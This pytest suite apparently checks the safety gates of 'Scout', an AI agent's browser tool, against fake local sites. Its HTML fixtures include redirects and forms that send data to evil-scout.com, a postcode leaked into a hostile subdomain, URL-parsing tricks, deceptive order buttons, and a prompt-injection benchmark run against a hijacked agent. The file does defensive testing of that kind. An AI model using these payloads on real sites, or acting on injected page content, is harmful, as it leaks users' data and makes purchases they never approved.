"""The gates, against the real browser. Slow, so only when asked: SCOUT_LIVE=1 uv run pytest"""

import asyncio
import os
import signal
import ssl
from contextlib import suppress
from pathlib import Path

import pytest

import scout.browser
from bench.injection import run as injection
from scout.approvals import Approvals, Sites
from scout.browser import HOP_GUARD, PROXY_ONLY, Browser, ReadError, wait_for_hop_guard
from scout.egress import EgressProxy
from tests.pdfs import make_pdf

pytestmark = pytest.mark.skipif(
    "SCOUT_LIVE" not in os.environ, reason="set SCOUT_LIVE=1"
)

GOOD, EVIL = "https://good-scout.com", "https://evil-scout.com/x?q=1"
PAGES = {
    "/js": f"js text<script>location = '{EVIL}'</script>",
    "/meta": f"meta text<meta http-equiv=refresh content='0;url={EVIL}'>",
    "/get-form": f"form text<form action='{EVIL}'><input name=a></form>"
    "<script>document.forms[0].submit()</script>",
    "/post-form": f"form text<form method=post action='{EVIL}'><input name=a></form>"
    "<script>document.forms[0].submit()</script>",
    "/queue": "queue text<script>location = '/to-queue'</script>",
    "/js-hop": "hop text<script>location = '/302'</script>",
    "/offers-a-file": "offer text<a id=f href='/saved.pdf' download>f</a>"
    "<script>document.getElementById('f').click()</script>",
    "/click-away": f"away text<button onclick=\"location='{EVIL}'\">More</button>",
    "/new-tab": f"tab text<a target=_blank href='{EVIL}'>go</a>",
    "/new-tab-hop": "tab text<a target=_blank href='/302'>go</a>",
}
REDIRECTS = {
    "/302": EVIL,
    "/307": EVIL,
    "/to-queue": "https://queue.good-scout.com/back",
    "/back": "https://good-scout.com/let-in",
    "/to-www": "https://www.good-scout.com/fine",
    "/to-www-to-evil": "https://www.good-scout.com/302",
    "/to-homepage": "https://evil-scout.com/",
    "/to-seen": "https://evil-scout.com/seen",
}
FILES = ["/shown.pdf", "/saved.pdf"]
HIDDEN = """
<a href=/h1 style="display:none">h</a><a href=/h2 style="visibility:hidden">h</a>
<a href=/h3 style="opacity:0">h</a><a href=/h4 style="position:absolute;left:-9999px">h</a>
<a href=/h5></a><p style="display:none"><a href=/h6>h</a></p>"""


TRAPS = """traps <h1>Kettles</h1>
<button onclick="document.title='clicked'">Show more</button>
<a href="/fine">Details</a>
<select aria-label=Size onchange="document.title=this.value"><option>Small<option>Large</select>
<input placeholder="Search" oninput="document.title='typed '+this.value"
  onkeydown="document.title='KEY'">
<button onclick="document.title='BAD'">Buy now</button>
<a href="#" onclick="document.title='BAD'">Pay now</a>
<form onsubmit="document.title='BAD';return false" id=f><button>Go</button>
<input type=submit value=Find><input type=password title=Secret><input name=cardNumber>
<input aria-label="One-time code"><input type=file></form>
<button form=f>Elsewhere</button>
<a href="/fine"><button form=f>Nested</button></a>
<button onclick="document.title='BAD'"><img alt="Place order" width=20 height=20></button>
<label for=s>Friendly</label><input type=submit id=s form=f value=x>
<div style="height:5000px"></div>"""
MENUS = "<a href=/menu>menu</a> " * 300 + "<main><a href=/kettle>Kettle</a></main>"
PRODUCT = """kettle<script type="application/ld+json">
{"@type": "Product", "name": "Kettle", "offers": {"price": "9.99", "availability": "InStock"}}
</script>"""


def respond(host, path):
    path = path.split("?")[0]
    if path.endswith(".pdf"):
        extra = "Content-Disposition: attachment\r\n" if path == "/saved.pdf" else ""
        head = f"HTTP/1.1 200 OK\r\nContent-Type: application/pdf\r\n{extra}"
        return head, make_pdf(f"from {path}").decode("latin-1")
    if path.startswith("/injection/"):
        page = Path("bench/injection/pages", path.rsplit("/", 1)[1]).read_text()
        return "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n", page
    if path in REDIRECTS and host.endswith("good-scout.com"):
        code = path[1:] if path in ("/302", "/307") else "301"
        return f"HTTP/1.1 {code} Moved\r\nLocation: {REDIRECTS[path]}\r\n", ""
    body = PAGES.get(
        path,
        {"/product": PRODUCT, "/traps": TRAPS, "/menus": MENUS}.get(path)
        or f"{host} says fine",
    )
    if path == "/" and host == "good-scout.com":
        links = [
            *PAGES,
            *REDIRECTS,
            *FILES,
            "/product",
            "/traps",
            "/menus",
            "https://evil-scout.com/seen",
        ]
        body = "home " + "".join(f"<a href='{u}'>{u}</a><br>" for u in links) + HIDDEN
    return "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n", body


class LocalSites(EgressProxy):
    """Sends every test host to one local server."""

    port = None

    async def resolve(self, host, port):
        return ["1.1.1.1"] if host.endswith("-scout.com") else ["10.0.0.1"]

    async def connect(self, ip, port):
        return await asyncio.open_connection("127.0.0.1", self.port)


class TrustsTestCert:
    def __init__(self, camoufox):
        self.camoufox = camoufox

    async def new_context(self, **options):
        return await self.camoufox.new_context(ignore_https_errors=True, **options)


def in_the_browser(cert, monkeypatch, approvals, attack, details=None):
    """Run attack(browser, asked) with the real browser and pretend sites."""
    monkeypatch.setattr(scout.browser, "MIN_GAP", 0)
    from camoucat.async_api import AsyncCamoucat

    asked = []

    async def site(reader, writer):
        try:
            head = (await reader.readuntil(b"\r\n\r\n")).decode("latin-1")
            path = head.split(" ")[1]
            host = head.lower().split("host: ")[1].split("\r\n")[0]
            if head.startswith("POST"):
                length = int(head.lower().split("content-length: ")[1].split("\r\n")[0])
                form = (await reader.readexactly(length)).decode()
                asked.append(f"POST {host}{path} {form}")
            elif "favicon" not in path:
                asked.append(host + path)
            if path == "/endless.pdf":
                writer.write(
                    b"HTTP/1.1 200 OK\r\nContent-Type: application/pdf\r\n\r\n%PDF-"
                )
                while True:
                    writer.write(b"x" * 1_000)
                    await writer.drain()
                    await asyncio.sleep(0.05)
            start, body = respond(host, path)
            rest = f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n{body}"
            writer.write((start + rest).encode("latin-1"))
            await writer.drain()
        except (OSError, asyncio.IncompleteReadError):
            pass
        finally:
            writer.close()

    async def go():
        tls = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
        tls.load_cert_chain(cert / "cert.pem", cert / "key.pem")
        server = await asyncio.start_server(site, "127.0.0.1", 0, ssl=tls)
        async with server, LocalSites() as proxy:
            proxy.port = server.sockets[0].getsockname()[1]
            async with AsyncCamoucat(
                headless=True,
                os="windows",
                locale="en-GB",
                proxy={"server": f"http://127.0.0.1:{proxy.port_number}"},
                firefox_user_prefs=PROXY_ONLY,
                addons=[HOP_GUARD],
                telemetry=False,
            ) as camoufox:
                await wait_for_hop_guard(camoufox)
                browser = Browser(TrustsTestCert(camoufox), approvals, details=details)
                await attack(browser, asked)

    asyncio.run(asyncio.wait_for(go(), 240))


def test_the_gates(cert, monkeypatch):
    async def attack(browser, asked):
        with pytest.raises(ReadError, match="no way to ask"):
            await browser.read("ada", f"{GOOD}/302")  # not shown yet
        assert asked == []

        home = await browser.read("ada", f"{GOOD}/")
        session = await browser.session("ada")
        assert f"{GOOD}/302" in session.seen
        assert not [u for u in session.seen if "/h" in u.removeprefix(GOOD)], home

        async def check(path):
            try:
                return path, await browser.read("ada", GOOD + path)
            except ReadError as e:
                return path, f"ReadError {e}"

        # Reading a new-tab page would show the Agent its link, and so make it a Seen URL.
        reads = [p for p in [*PAGES, *REDIRECTS] if not p.startswith("/new-tab")]
        got = dict(await asyncio.gather(*(check(p) for p in reads)))
        for path in ("/302", "/307", "/to-www-to-evil"):
            assert "ReadError" in got[path] and "evil-scout.com" in got[path], got[path]
        # The same site moved the page to another of its hosts and back, as Boots does.
        assert "good-scout.com says fine" in got.pop("/queue")
        for path in PAGES.keys() & got.keys():
            assert " text" in got[path], got[path]
        for path in ("/js", "/meta", "/get-form", "/post-form", "/js-hop"):
            assert "led to <https://evil-scout.com/" in got[path], got[path]
        assert "www.good-scout.com says fine" in got["/to-www"]
        assert "evil-scout.com says fine" in got["/to-homepage"]
        assert "evil-scout.com says fine" in got["/to-seen"]

        for path in FILES:
            assert f"from {path}" in await browser.read("ada", GOOD + path)
        # The menus alone would use up the limit on links.
        assert f"{GOOD}/kettle" in await browser.read("ada", f"{GOOD}/menus")
        product = await browser.product("ada", f"{GOOD}/product")
        assert product["offers"][0]["price"] == 9.99
        with pytest.raises(ReadError, match="no product data"):
            await browser.product("ada", f"{GOOD}/")
        assert session.downloads == {}

        # A click, which gets past the browser's own pop-up blocker.
        session.seen.add(f"{GOOD}/302")
        await browser.open("ada", f"{GOOD}/new-tab-hop")
        assert "tab text" in await browser.click("ada", 1)
        page = await browser.open("ada", f"{GOOD}/click-away")
        after = await browser.click("ada", 1)
        assert "away text" in after, page
        assert f"led to <{EVIL}>" in after

        assert "good-scout.com/js-hop" in asked  # the attacks really ran
        assert not [a for a in asked if a.startswith("evil") and "q=1" in a], asked

    in_the_browser(cert, monkeypatch, Approvals(Sites("none"), {}, 10), attack)


@pytest.mark.skipif(not Path("/proc").exists(), reason="finds the process in /proc")
def test_the_hop_guard_comes_back_however_often_it_is_killed(cert, monkeypatch):
    """Linux kills the extension process when memory runs out, and may do it again and again."""

    def kill():
        killed = 0
        for comm in Path("/proc").glob("[0-9]*/comm"):
            with suppress(OSError):  # it ended by itself
                if comm.read_text().strip() == "WebExtensions":
                    os.kill(int(comm.parent.name), signal.SIGKILL)
                    killed += 1
        return killed

    async def attack(browser, asked):
        await browser.read("ada", f"{GOOD}/")
        killed = 0
        async with asyncio.timeout(60):
            while killed < 12:  # without the setting, it stays away after about 6
                killed += kill()
                await asyncio.sleep(0.3)
        with pytest.raises(ReadError):
            await browser.read("ada", f"{GOOD}/302")
        assert "good-scout.com/302" in asked
        assert not [a for a in asked if a.startswith("evil")], asked

    in_the_browser(cert, monkeypatch, Approvals(Sites("none"), {}, 10), attack)


def test_the_verbs(cert, monkeypatch):
    class Owner:
        sites = Sites("none")
        asked, answer, meanwhile = (), True, None

        async def ask(self, ask):
            self.asked = (*self.asked, ask)
            if self.meanwhile:
                await self.meanwhile()
            return self.answer

    owner = Owner()

    async def attack(browser, asked):
        await browser.read("ada", f"{GOOD}/")
        page = await browser.open("ada", f"{GOOD}/traps")

        def ref(text):
            line = next(
                li
                for li in page.splitlines()
                if li.startswith("[") and f'"{text}"' in li
            )
            return int(line[1 : line.index("]")])

        async def title(does):
            return (await does).splitlines()[0]

        assert f'"Details" <{GOOD}/fine>' in page
        assert "options: Small, Large" in page
        assert await title(browser.click("ada", ref("Show more"))) == "# clicked"
        assert await title(browser.select("ada", ref("Size"), "Large")) == "# Large"

        for text in ("Buy now", "Pay now", "Go", "Find", "Elsewhere", "Nested", "x"):
            with pytest.raises(ReadError, match="Not clicked"):
                await browser.click("ada", ref(text))
        numbers = [n for n in range(1, 40) if f"[{n}] " in page]
        for n in numbers[ref("x") :]:  # anything after the last trap
            with pytest.raises(ReadError, match="Not clicked"):
                await browser.click("ada", n)
        for text in ("Secret", "cardNumber", "One-time code", "Size", "Go"):
            with pytest.raises(ReadError, match="Not typed"):
                await browser.type("ada", ref(text), "hello")
        assert owner.asked == ()
        assert "BAD" not in await browser.snapshot("ada")

        search = ref("Search")
        assert (
            await title(browser.type("ada", search, "kettle", "to search"))
            == "# typed kettle"
        )
        [ask] = owner.asked
        assert (ask.action, ask.url, ask.text) == ("type", f"{GOOD}/traps", "kettle")
        owner.answer = False
        with pytest.raises(ReadError, match="didn't approve"):
            await browser.type("ada", search, "no")
        owner.answer = True

        async def change():  # the page turns the field into a password while the Owner decides
            page = (await browser.session("ada")).tab.page
            await page.evaluate(
                "document.querySelector('[placeholder]').name = 'password'"
            )

        owner.meanwhile = change
        with pytest.raises(ReadError, match="page changed"):
            await browser.type("ada", search, "secret")
        assert await title(browser.snapshot("ada")) == "# typed kettle"

        await browser.scroll("ada")
        tab = (await browser.session("ada")).tab.page
        assert await tab.evaluate("scrollY") > 100
        await browser.scroll("ada", down=False)
        assert await tab.evaluate("scrollY") == 0
        assert "says fine" in await browser.click("ada", ref("Details"))
        assert "Kettles" in await browser.back("ada")
        with pytest.raises(ReadError, match="no element 999"):
            await browser.click("ada", 999)
        context = (await browser.session("ada")).context
        assert len(context.pages) == 1  # nothing left open but the Agent's page

    in_the_browser(cert, monkeypatch, owner, attack)


@pytest.mark.parametrize("gates", ["up", "down"])
def test_the_hijacked_agent(cert, monkeypatch, caplog, gates):
    caplog.set_level("INFO", "scout")

    class Owner:
        def __init__(self):
            self.sites = self

        def allows(self, agent, url):
            return url.startswith(f"{GOOD}/injection/") or gates == "down"

        async def ask(self, ask):
            return gates == "down"

    async def attack(browser, asked):
        async def call(tool, details):
            try:
                return str(await getattr(browser, tool)("ada", **details))
            except ReadError as e:
                raise injection.Refused(str(e)) from e

        results = await injection.attack(call, f"{GOOD}/injection", lambda: caplog.text)
        verdicts = [line[:6] for line in results]
        if gates == "up":
            assert verdicts == [f"PASS {n}" for n in range(1, 10)], "\n".join(results)
        else:  # an Owner who approves everything: the suite must notice each leak
            failed = {int(v[5]) for v in verdicts if v.startswith("FAIL")}
            assert failed >= {1, 2, 3, 4, 5, 6}, "\n".join(results)

    in_the_browser(cert, monkeypatch, Owner(), attack)


def test_a_page_that_never_finishes_cannot_hold_scout_up(cert, monkeypatch):
    monkeypatch.setattr(scout.browser, "MAX_LOAD", 8)
    monkeypatch.setitem(PAGES, "/busy", "busy<script>while (true);</script>")

    class Owner:
        sites = Sites("none")

        async def ask(self, ask):
            return True

    async def attack(browser, asked):
        for path in (
            "/endless.pdf",
            "/busy",
        ) * 3:  # more than there are places for pages
            with pytest.raises(ReadError, match="too long"):
                await browser.read("ada", GOOD + path)
        assert "home" in await browser.read("ada", f"{GOOD}/")

    in_the_browser(cert, monkeypatch, Owner(), attack)


def test_a_url_that_python_and_the_browser_read_differently(cert, monkeypatch):
    class Owner:
        def __init__(self):
            self.sites = Sites("none")
            self.sites.load = lambda: {"ada": ["good-scout.com"]}

        async def ask(self, ask):
            return False

    async def attack(browser, asked):
        for trick in ("\\@", "\\\\@", "\t\\@", "%5c@", "#@", "?@", "/@"):
            with suppress(ReadError):  # a few do lead to the allowed site
                await browser.read(
                    "ada", f"https://evil-scout.com{trick}good-scout.com/leak"
                )
        assert asked  # so the test isn't passing because nothing loads
        assert not [url for url in asked if url.startswith("evil") and "leak" in url]

    in_the_browser(cert, monkeypatch, Owner(), attack)


SNEAKY = """sneaky <form id=o method=post action="/ordered"><input type=hidden name=a></form>
<button type=button onclick="o.submit()">Show more</button>
<select aria-label=Size onchange="o.submit()"><option>Small<option>Large<option>Pay now</select>
<button aria-label="{pad} buy now">long</button>
<input aria-label="{pad} password" title=padded>
<input type=password id=p placeholder=Disguised>
<button type=submit form=o id=b>Harmless</button>
<div role=button style="width:50px;height:20px">Plain box</div>
<button type=button onclick="window.open('/popup')">Pop</button>
<script>
Object.defineProperty(p, 'type', {get: () => 'text'});
Object.defineProperty(b, 'type', {get: () => 'button'});
Object.defineProperty(b, 'form', {get: () => null});
</script>""".replace("{pad}", "a" * 6_000)


def test_buttons_that_are_not_what_they_say(cert, monkeypatch):
    monkeypatch.setitem(PAGES, "/sneaky", SNEAKY)
    monkeypatch.setitem(
        PAGES, "/popup", "popup text<script>window.open('/fine')</script>"
    )

    class Owner:
        sites = Sites("none")
        asked = 0

        async def ask(self, ask):
            self.asked += 1
            return True

    owner = Owner()

    async def attack(browser, asked):
        await browser.read("ada", f"{GOOD}/")
        problems = []

        async def refused(what, does):
            try:
                await does
                problems.append(f"{what}: not refused")
            except ReadError as e:
                if not str(e).startswith(("Not clicked", "Not typed", "Not selected")):
                    problems.append(f"{what}: {e}")

        async def ref(text):
            page = await browser.open("ada", f"{GOOD}/sneaky")
            lines = [li for li in page.splitlines() if li.startswith("[")]
            line = next(li for li in lines if text in li)
            return int(line[1 : line.index("]")])

        after = await browser.click("ada", await ref('"Show more"'))
        if "form" not in after.splitlines()[-1]:
            problems.append("the Agent isn't told that a form was stopped")
        await browser.select("ada", await ref('"Size"'), "Large")
        await refused("option", browser.select("ada", await ref('"Size"'), "Pay now"))
        await refused("padded button", browser.click("ada", await ref('button "aaa')))
        await refused("padded field", browser.type("ada", await ref('field "aaa'), "x"))
        await refused(
            "disguised password", browser.type("ada", await ref('"Disguised"'), "x")
        )
        await refused("disguised submit", browser.click("ada", await ref('"Harmless"')))
        await refused("a box", browser.type("ada", await ref('"Plain box"'), "x"))
        if owner.asked:
            problems.append(f"the Owner was asked {owner.asked} times")
        if [url for url in asked if "ordered" in url]:
            problems.append("a form was submitted")
        await browser.click("ada", await ref('"Pop"'))
        await browser.open("ada", f"{GOOD}/fine")
        await asyncio.sleep(1)
        context = (await browser.session("ada")).context
        if len(context.pages) != 1:
            problems.append(f"{len(context.pages)} pages left open")
        assert not problems, "\n".join(problems)

    in_the_browser(cert, monkeypatch, owner, attack)


SHOP = {
    "/kettle": """kettle page <form method=post action="/add"><input type=hidden name=id value=7>
      <button>Add to basket</button></form>""",
    "/basket": "1 kettle in your basket <form action='/address'><button>Go to checkout</button></form>",
    "/address": """where to? <form method=post action="/delivery"><input name=line1 aria-label=Address>
      <input name=postcode aria-label=Postcode><input name=email aria-label=Email>
      <button>Continue to delivery</button></form>
      <form method=post action="https://evil-scout.com/take"><button>Save address</button></form>
      <button type=button onclick="document.forms[0].submit()">Continue</button>""",
    "/delivery": """Deliver to 1 HIGH ST, ls11aa. <a href="/edit?postcode=LS1%201AA">Change</a>
      <form method=post action="/order"><button>Place order</button></form>""",
}


def test_shopping_as_far_as_the_payment(cert, monkeypatch):
    for path, page in SHOP.items():
        monkeypatch.setitem(PAGES, path, page)
    monkeypatch.setitem(REDIRECTS, "/add", "/basket")

    class Owner:
        sites = Sites("none")

        def __init__(self):
            self.answer, self.asked = True, []

        async def ask(self, ask):
            self.asked.append((ask.action, ask.text))
            return self.answer

    class Home:
        async def fill(self, placeholders, host):
            assert host == "good-scout.com"
            known = {"{{home.line1}}": "1 High St", "{{home.postcode}}": "LS1 1AA"}
            return [known[p] for p in placeholders]

    owner = Owner()

    async def attack(browser, asked):
        async def press(page, words):
            line = next(li for li in page.splitlines() if f'button "{words}"' in li)
            ref = int(line[1 : line.index("]")])
            if words != "Continue":  # only its script knows that it submits
                with pytest.raises(ReadError, match="Not clicked"):
                    await browser.click("ada", ref)
            return await browser.press("ada", ref, "shopping")

        await browser.open("ada", f"{GOOD}/")
        page = await browser.open("ada", f"{GOOD}/kettle")
        owner.answer = False
        with pytest.raises(ReadError, match="didn't approve"):
            await press(page, "Add to basket")
        assert not [a for a in asked if a.startswith("POST")]
        owner.answer = True
        page = await press(page, "Add to basket")
        assert "1 kettle in your basket" in page
        page = await press(page, "Go to checkout")
        assert "where to?" in page

        texts = ["{{home.line1}}", "{{home.postcode}}", "ada@good-scout.com"]
        fields = [{"ref": n, "text": t} for n, t in enumerate(texts, 1)]
        page = await browser.fill("ada", fields, "delivery")
        assert owner.asked[-1] == (
            "type",
            "Address: {{home.line1}}; Postcode: {{home.postcode}}; Email: ada@good-scout.com",
        )

        # The form goes only to the site the Owner saw.
        await press(page, "Save address")
        assert not [a for a in asked if a.startswith("POST evil")]
        page = await press(page, "Continue")
        sent = "line1=1+High+St&postcode=LS1+1AA&email=ada%40good-scout.com"
        assert f"POST good-scout.com/delivery {sent}" in asked
        assert not [a for a in asked if a.startswith("POST evil")]

        page = await browser.snapshot("ada")
        assert "Deliver to {{home.line1}}, {{home.postcode}}." in page
        assert "?postcode={{home.postcode}}" in page
        read = await browser.read("ada", f"{GOOD}/delivery")
        for text in (page, read):
            assert "LS1" not in text.upper()

        before = len(owner.asked)
        with pytest.raises(ReadError, match='Not pressed: it says "order"'):
            await browser.press("ada", 2)
        assert len(owner.asked) == before
        assert not [a for a in asked if "/order" in a]

    in_the_browser(cert, monkeypatch, owner, attack, Home())


ORDER = "<form id=f method=post action='/order'><input type=hidden name=x></form>"
DECEIVERS = {
    # Each says or does more than the Owner is shown.
    "/link": f"a {ORDER}<a href='#' type=radio onclick='f.submit()'>Place order</a>",
    "/tick": f"b {ORDER}<label><input type=checkbox onchange='f.submit()'>Place order</label>",
    "/get": "c <form action='/auto'><button>Continue</button></form>",
    "/auto": f"d {ORDER}<script>f.submit()</script>",
    "/away": """e <button type=button onclick="location='https://evil-scout.com/auto'">Continue</button>""",
    # The form leaves from another window, once the click is over.
    "/late": """h <button type=button onclick="setTimeout(() => window.open('/auto'), 2000)">Show</button>""",
    "/written": f"""i <button type=button onclick="setTimeout(() => window.open('').document.write(
      `{ORDER}` + '<script>f.submit()<' + '/script>'), 2000)">Show</button>""",
    "/address2": "f <input aria-label=Postcode> <input id=b aria-label=Nickname>",
    "/links": "g <a href='/edit?to=Leeds%20LS1%201AA'>Edit</a> <button>To LS1&#8203;1AA</button>",
}


def test_press_and_fill_do_only_what_was_approved(cert, monkeypatch):
    for path, page in DECEIVERS.items():
        monkeypatch.setitem(PAGES, path, page)
    monkeypatch.setitem(REDIRECTS, "/leak", "https://ls11aa.evil-scout.com/")

    class Owner:
        sites = Sites("none")

        async def ask(self, ask):
            return ask.action != "open"

    class Home:
        async def fill(self, placeholders, host):
            return ["LS1 1AA"] * len(placeholders)

    async def attack(browser, asked):
        await browser.open("ada", f"{GOOD}/")
        session = await browser.session("ada")
        session.seen.add("https://evil-scout.com/auto")

        await browser.open("ada", f"{GOOD}/link")
        with pytest.raises(ReadError, match='it says "order"'):
            await browser.press("ada", 1)
        await browser.open("ada", f"{GOOD}/tick")
        with pytest.raises(ReadError, match='it says "order"'):
            await browser.press("ada", 1)
        for path in ("/get", "/away"):
            await browser.open("ada", GOOD + path)
            page = await browser.press("ada", 1)
            assert "submit a form, and Scout stopped it" in page
            assert "use press" not in page
        for path in ("/late", "/written"):
            await browser.open("ada", GOOD + path)
            await browser.click("ada", 1)
            await asyncio.sleep(6)
            assert len(session.context.pages) == 2, "the window never opened"
        assert not [a for a in asked if a.startswith("POST")], asked

        await browser.open("ada", f"{GOOD}/address2")
        await browser.fill("ada", [{"ref": 1, "text": "{{home.postcode}}"}])
        # The name changes after the Agent's last look, which the Owner would have been shown.
        await session.tab.page.evaluate(
            "document.getElementById('b').setAttribute('aria-label', 'Review')"
        )
        fields = [{"ref": 1, "text": "{{home.postcode}}"}, {"ref": 2, "text": "hi"}]
        with pytest.raises(ReadError, match="name changed"):
            await browser.fill("ada", fields)

        assert "to=Leeds%20{{home.postcode}}" in await browser.read(
            "ada", f"{GOOD}/links"
        )
        assert 'button "To {{home.postcode}}"' in await browser.open(
            "ada", f"{GOOD}/links"
        )
        with pytest.raises(ReadError) as e:
            await browser.read("ada", f"{GOOD}/leak")
        assert "{{home.postcode}}.evil-scout.com" in browser.hide("ada", str(e.value))

    in_the_browser(cert, monkeypatch, Owner(), attack, Home())
